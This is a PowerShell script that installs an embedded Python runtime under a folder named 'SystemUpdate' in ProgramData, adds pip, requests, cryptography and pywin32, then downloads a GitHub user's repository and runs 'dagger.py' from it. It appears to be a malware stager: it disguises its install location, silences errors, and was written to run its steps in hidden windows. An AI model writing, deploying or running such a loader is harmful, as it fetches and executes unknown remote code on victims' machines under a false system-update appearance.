# ==========================================
# CONFIGURATION
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "C:\ProgramData\SystemUpdate"
$PythonPath = "$BasePath\python_embed"
$ProjectPath = "$BasePath\my_app"
$EntryScript = "dagger.py"

$ErrorActionPreference = "Stop"

# 1. Setup Directories
if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

# Helper for downloading using Windows System Proxy automatically
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    
    # curl.exe uses system proxy by default if no proxy flag is provided
    curl.exe -L -o "$Dest" "$Url" --fail --silent --show-error
    
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $Dest)) {
        # Invoke-WebRequest automatically uses [System.Net.WebRequest]::DefaultWebProxy
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

# 2. Download and Extract Python
$PyZip = "$BasePath\py_embed.zip"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
}

$PythonExe = "$PythonPath\python.exe"

# 3. Setup PIP and Dependencies
$GetPipPath = "$BasePath\get-pip.py"
if (-not (Test-Path "$PythonPath\Scripts\pip.exe")) {
    Download-File -Url $GetPipUrl -Dest $GetPipPath
    
    # Install pip (Automatically uses system proxy settings)
    Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet" -Wait -WindowStyle #Hidden

    # Enable 'site' in ._pth
    $PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
    if ($PthFile) {
        $Content = Get-Content $PthFile.FullName
        $NewContent = $Content -replace '#\s*import site', 'import site'
        Set-Content -Path $PthFile.FullName -Value $NewContent
    }
    
    # Install required libraries (Automatically uses system proxy settings)
    Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet" -Wait -WindowStyle #Hidden
}

# 4. Download and Extract Project
$PrZip = "$BasePath\my_app.zip"
Download-File -Url $ProjectUrl -Dest $PrZip

# Clean out old project folder to prevent nested folder issues
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }
Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force -ErrorAction SilentlyContinue

# 5. Fix GitHub Folder Structure
$TargetScript = "$ProjectPath\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) {
        $TargetScript = "$($SubDir.FullName)\$EntryScript"
    }
}

if (-not (Test-Path $TargetScript)) {
    Exit 
}

# 6. Run Application
Set-Location (Split-Path $TargetScript)

# ==========================================
# HERE IS HOW YOU SEE THE RESULTS:
# ==========================================
# We set -WindowStyle Normal so the window stays open and you can see the output.
# If you want it hidden again later, change it to -WindowStyle Hidden.

Write-Host "Setup complete. Starting $EntryScript..." -ForegroundColor Green
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript" -WindowStyle Normal